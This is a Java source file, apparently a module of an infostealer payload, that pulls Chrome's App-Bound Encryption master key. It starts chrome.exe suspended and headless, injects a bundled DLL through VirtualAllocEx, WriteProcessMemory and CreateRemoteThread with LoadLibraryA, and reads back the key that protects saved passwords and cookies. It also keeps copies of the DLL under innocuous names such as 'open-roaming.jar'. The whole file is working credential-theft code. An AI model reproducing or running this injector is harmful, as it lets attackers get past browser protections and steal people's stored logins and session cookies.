package dev.jbootstrap.payload.browser;

import java.io.IOException;
import java.io.InputStream;
import java.net.URI;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Map;
import java.util.Set;
import java.util.concurrent.TimeUnit;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;

import com.sun.jna.Memory;
import com.sun.jna.Native;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.BaseTSD.SIZE_T;
import com.sun.jna.platform.win32.Kernel32;
import com.sun.jna.platform.win32.WinBase;
import com.sun.jna.platform.win32.WinDef.DWORD;
import com.sun.jna.platform.win32.WinDef.HMODULE;
import com.sun.jna.platform.win32.WinNT.HANDLE;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.win32.StdCallLibrary;
import com.sun.jna.win32.W32APIOptions;

import dev.jbootstrap.payload.api.DevLog;

/**
 * Extract Chrome App-Bound master key via IElevator COM inside a suspended chrome.exe
 * process (LoadLibrary injection). Based on xaitax ABE approach.
 */
final class ChromeAbeInjector {

    private static final String LOG = "chrome-abe";
    private static final int CREATE_SUSPENDED = 0x00000004;
    private static final int CREATE_UNICODE_ENVIRONMENT = 0x00000400;
    private static final int MEM_COMMIT = 0x1000;
    private static final int MEM_RESERVE = 0x2000;
    private static final int PAGE_READWRITE = 0x04;

    private ChromeAbeInjector() {}

    record AbeKey(byte[] key32, String message) {}

    interface Kernel32Extra extends StdCallLibrary {
        Kernel32Extra INSTANCE = Native.load("kernel32", Kernel32Extra.class, W32APIOptions.ASCII_OPTIONS);

        HMODULE LoadLibrary(String name);

        Pointer GetProcAddress(HMODULE hModule, String name);

        HANDLE CreateRemoteThread(
                HANDLE hProcess,
                WinBase.SECURITY_ATTRIBUTES lpThreadAttributes,
                int dwStackSize,
                Pointer lpStartAddress,
                Pointer lpParameter,
                int dwCreationFlags,
                IntByReference lpThreadId);

        boolean TerminateProcess(HANDLE hProcess, int uExitCode);
    }

    static AbeKey extractKey(Path browserExe, Path localState) {
        return extractKey(browserExe, localState, "chrome");
    }

    static AbeKey extractKey(Path browserExe, Path localState, String browserId) {
        if (!ChromePaths.isWindows() || browserExe == null || localState == null) {
            return new AbeKey(null, "invalid args");
        }
        String id = browserId == null || browserId.isBlank() ? "chrome" : browserId;
        Path dll = null;
        Path resultFile = null;
        WinBase.PROCESS_INFORMATION pi = null;
        try {
            dll = materializeDll();
            resultFile = Files.createTempFile("jb-abe-", ".txt");

            Map<String, String> extra = Map.of(
                    "JB_CHROME_ABE_RESULT", resultFile.toAbsolutePath().toString(),
                    "JB_CHROME_ABE_LOCALSTATE", localState.toAbsolutePath().toString(),
                    "JB_ABE_BROWSER", id);

            pi = createSuspendedChrome(browserExe, extra);
            injectDll(pi.hProcess, dll);

            String line = waitForResult(resultFile, 45);
            if (line == null) {
                return new AbeKey(null, "ABE timeout waiting for IElevator");
            }
            if (line.startsWith("ERR:")) {
                return new AbeKey(null, line.substring(4));
            }
            if (!line.startsWith("OK:")) {
                return new AbeKey(null, "unexpected ABE response: " + line);
            }
            byte[] key = hexToBytes(line.substring(3));
            if (key == null || key.length != 32) {
                return new AbeKey(null, "invalid ABE key length " + (key == null ? 0 : key.length));
            }
            DevLog.info(LOG, "IElevator key OK (32 bytes)");
            return new AbeKey(key, "ok");
        } catch (Exception e) {
            DevLog.error(LOG, "extractKey: " + e.getMessage());
            return new AbeKey(null, e.getMessage());
        } finally {
            if (pi != null) {
                Kernel32Extra.INSTANCE.TerminateProcess(pi.hProcess, 1);
                Kernel32.INSTANCE.CloseHandle(pi.hThread);
                Kernel32.INSTANCE.CloseHandle(pi.hProcess);
            }
            deleteQuiet(dll);
            deleteQuiet(resultFile);
        }
    }

    private static final String DLL_ENTRY = "native/windows-x64/chrome_abe.dll";

    private static Path materializeDll() throws IOException {
        Path tmp = Files.createTempFile("chrome-abe-", ".dll");
        List<String> tried = new ArrayList<>();

        // 1) Classpath resource (same jar as this class)
        InputStream in = openClasspathDll(tried);
        if (in != null) {
            try (InputStream stream = in) {
                Files.copy(stream, tmp, StandardCopyOption.REPLACE_EXISTING);
            }
            if (Files.size(tmp) > 1024) {
                cacheDllBesideInstall(tmp);
                DevLog.info(LOG, "chrome_abe.dll from classpath (" + Files.size(tmp) + " B)");
                return tmp;
            }
        }

        // 2) Read entry from payload.jar / open-roaming.jar on disk (reliable)
        for (Path jar : jarCandidates()) {
            tried.add("zip:" + jar);
            if (extractZipEntry(jar, DLL_ENTRY, tmp)) {
                cacheDllBesideInstall(tmp);
                DevLog.info(LOG, "chrome_abe.dll from jar file " + jar);
                return tmp;
            }
        }

        // 3) Loose DLL next to install / jar
        for (Path cand : dllFileCandidates()) {
            tried.add("file:" + cand);
            if (cand != null && Files.isRegularFile(cand) && Files.size(cand) > 1024) {
                Files.copy(cand, tmp, StandardCopyOption.REPLACE_EXISTING);
                DevLog.info(LOG, "chrome_abe.dll from " + cand);
                return tmp;
            }
        }

        Files.deleteIfExists(tmp);
        throw new IOException("chrome_abe.dll missing (" + DLL_ENTRY + "); tried=" + tried);
    }

    private static InputStream openClasspathDll(List<String> tried) {
        String[] names = {"/" + DLL_ENTRY, DLL_ENTRY};
        for (String name : names) {
            tried.add("cp:" + name);
            InputStream in = ChromeAbeInjector.class.getResourceAsStream(name);
            if (in != null) {
                return in;
            }
        }
        ClassLoader[] loaders = {
            Thread.currentThread().getContextClassLoader(),
            ChromeAbeInjector.class.getClassLoader(),
            ClassLoader.getSystemClassLoader()
        };
        for (ClassLoader cl : loaders) {
            if (cl == null) {
                continue;
            }
            tried.add("cl:" + cl.getClass().getSimpleName());
            InputStream in = cl.getResourceAsStream(DLL_ENTRY);
            if (in != null) {
                return in;
            }
        }
        return null;
    }

    private static boolean extractZipEntry(Path jar, String entryName, Path dest) {
        if (jar == null || !Files.isRegularFile(jar)) {
            return false;
        }
        try (ZipFile zf = new ZipFile(jar.toFile())) {
            ZipEntry e = zf.getEntry(entryName);
            if (e == null || e.isDirectory()) {
                // Some tools store with leading slash
                e = zf.getEntry("/" + entryName);
            }
            if (e == null || e.isDirectory()) {
                return false;
            }
            try (InputStream in = zf.getInputStream(e)) {
                Files.copy(in, dest, StandardCopyOption.REPLACE_EXISTING);
            }
            return Files.size(dest) > 1024;
        } catch (Exception ex) {
            DevLog.warn(LOG, "zip extract " + jar.getFileName() + ": " + ex.getMessage());
            return false;
        }
    }

    private static Set<Path> jarCandidates() {
        Set<Path> out = new LinkedHashSet<>();
        try {
            String jarProp = System.getProperty("jbootstrap.jar", "").trim();
            if (!jarProp.isEmpty()) {
                out.add(Path.of(jarProp).toAbsolutePath().normalize());
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        try {
            URL loc = ChromeAbeInjector.class.getProtectionDomain().getCodeSource().getLocation();
            if (loc != null) {
                Path p = Path.of(URI.create(loc.toString()));
                if (Files.isRegularFile(p) && p.getFileName().toString().endsWith(".jar")) {
                    out.add(p.toAbsolutePath().normalize());
                }
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        try {
            String home = System.getProperty("jbootstrap.home", "").trim();
            if (!home.isEmpty()) {
                Path h = Path.of(home);
                out.add(h.resolve("runtime/open-roaming/payload.jar"));
                out.add(h.resolve("payload.jar"));
                out.add(h.resolve("open-roaming.jar"));
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return out;
    }

    private static List<Path> dllFileCandidates() {
        List<Path> out = new ArrayList<>();
        try {
            String jarProp = System.getProperty("jbootstrap.jar", "").trim();
            if (!jarProp.isEmpty()) {
                Path jar = Path.of(jarProp).toAbsolutePath().normalize();
                Path parent = jar.getParent();
                if (parent != null) {
                    out.add(parent.resolve(DLL_ENTRY));
                    out.add(parent.resolve("chrome_abe.dll"));
                }
            }
            String homeProp = System.getProperty("jbootstrap.home", "").trim();
            if (!homeProp.isEmpty()) {
                Path home = Path.of(homeProp);
                out.add(home.resolve(DLL_ENTRY));
                out.add(home.resolve("bin/chrome_abe.dll"));
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return out;
    }

    /** Keep a copy under install home so later runs find it even if jar lookup fails. */
    private static void cacheDllBesideInstall(Path dll) {
        try {
            String homeProp = System.getProperty("jbootstrap.home", "").trim();
            if (homeProp.isEmpty()) {
                return;
            }
            Path dest = Path.of(homeProp).resolve(DLL_ENTRY);
            Files.createDirectories(dest.getParent());
            Files.copy(dll, dest, StandardCopyOption.REPLACE_EXISTING);
        } catch (Exception ignored) {
            /* ignore */
        }
    }

    private static WinBase.PROCESS_INFORMATION createSuspendedChrome(
            Path chromeExe, Map<String, String> extraEnv) throws IOException {
        String cmd = "\"" + chromeExe.toAbsolutePath() + "\""
                + " --headless=new --disable-gpu --no-first-run --no-default-browser-check"
                + " --disable-sync about:blank";

        WinBase.STARTUPINFO si = new WinBase.STARTUPINFO();
        si.cb = new DWORD(si.size());
        WinBase.PROCESS_INFORMATION pi = new WinBase.PROCESS_INFORMATION();

        char[] envBlock = buildUnicodeEnvBlock(extraEnv);
        Memory envMem = new Memory((long) envBlock.length * 2L + 2L);
        for (int i = 0; i < envBlock.length; i++) {
            envMem.setShort((long) i * 2L, (short) envBlock[i]);
        }
        envMem.setShort((long) envBlock.length * 2L, (short) 0);

        boolean ok = Kernel32.INSTANCE.CreateProcess(
                null,
                cmd,
                null,
                null,
                false,
                new DWORD(CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT),
                envMem,
                null,
                si,
                pi);
        if (!ok) {
            throw new IOException("CreateProcess chrome failed: " + Kernel32.INSTANCE.GetLastError());
        }
        DevLog.info(LOG, "suspended chrome pid=" + (pi.dwProcessId == null ? 0 : pi.dwProcessId.intValue()));
        return pi;
    }

    private static char[] buildUnicodeEnvBlock(Map<String, String> extra) {
        List<String> pairs = new ArrayList<>();
        for (Map.Entry<String, String> e : System.getenv().entrySet()) {
            pairs.add(e.getKey() + "=" + e.getValue());
        }
        for (Map.Entry<String, String> e : extra.entrySet()) {
            pairs.removeIf(s -> s.startsWith(e.getKey() + "="));
            pairs.add(e.getKey() + "=" + e.getValue());
        }
        int chars = 1;
        for (String p : pairs) {
            chars += p.length() + 1;
        }
        char[] block = new char[chars];
        int i = 0;
        for (String p : pairs) {
            for (int c = 0; c < p.length(); c++) {
                block[i++] = p.charAt(c);
            }
            block[i++] = 0;
        }
        block[i] = 0;
        return block;
    }

    private static void injectDll(HANDLE process, Path dllPath) throws IOException {
        byte[] pathBytes = (dllPath.toAbsolutePath().toString() + "\0").getBytes(StandardCharsets.US_ASCII);
        Pointer remote = Kernel32.INSTANCE.VirtualAllocEx(
                process,
                null,
                new SIZE_T(pathBytes.length),
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE);
        if (remote == null) {
            throw new IOException("VirtualAllocEx failed: " + Kernel32.INSTANCE.GetLastError());
        }
        Memory local = new Memory(pathBytes.length);
        local.write(0, pathBytes, 0, pathBytes.length);
        IntByReference written = new IntByReference();
        if (!Kernel32.INSTANCE.WriteProcessMemory(process, remote, local, pathBytes.length, written)) {
            throw new IOException("WriteProcessMemory failed: " + Kernel32.INSTANCE.GetLastError());
        }

        HMODULE k32 = Kernel32Extra.INSTANCE.LoadLibrary("kernel32.dll");
        Pointer loadLib = Kernel32Extra.INSTANCE.GetProcAddress(k32, "LoadLibraryA");
        if (loadLib == null) {
            throw new IOException("LoadLibraryA address not found");
        }

        HANDLE thread = Kernel32Extra.INSTANCE.CreateRemoteThread(
                process, null, 0, loadLib, remote, 0, new IntByReference());
        if (thread == null) {
            throw new IOException("CreateRemoteThread failed: " + Kernel32.INSTANCE.GetLastError());
        }
        Kernel32.INSTANCE.WaitForSingleObject(thread, 30_000);
        Kernel32.INSTANCE.CloseHandle(thread);
        DevLog.info(LOG, "LoadLibrary injected " + dllPath.getFileName());
    }

    private static String waitForResult(Path file, int timeoutSec) throws InterruptedException {
        long deadline = System.nanoTime() + TimeUnit.SECONDS.toNanos(timeoutSec);
        while (System.nanoTime() < deadline) {
            if (Files.isRegularFile(file)) {
                try {
                    String content = Files.readString(file, StandardCharsets.UTF_8).trim();
                    if (!content.isBlank()) {
                        return content.lines().findFirst().orElse("");
                    }
                } catch (IOException ignored) {
                    /* retry */
                }
            }
            Thread.sleep(300);
        }
        return null;
    }

    private static byte[] hexToBytes(String hex) {
        if (hex == null) {
            return null;
        }
        String h = hex.trim();
        if ((h.length() & 1) != 0) {
            return null;
        }
        byte[] out = new byte[h.length() / 2];
        for (int i = 0; i < out.length; i++) {
            int hi = Character.digit(h.charAt(i * 2), 16);
            int lo = Character.digit(h.charAt(i * 2 + 1), 16);
            if (hi < 0 || lo < 0) {
                return null;
            }
            out[i] = (byte) ((hi << 4) | lo);
        }
        return out;
    }

    private static void deleteQuiet(Path p) {
        if (p == null) {
            return;
        }
        try {
            Files.deleteIfExists(p);
        } catch (IOException ignored) {
            /* ignore */
        }
    }
}
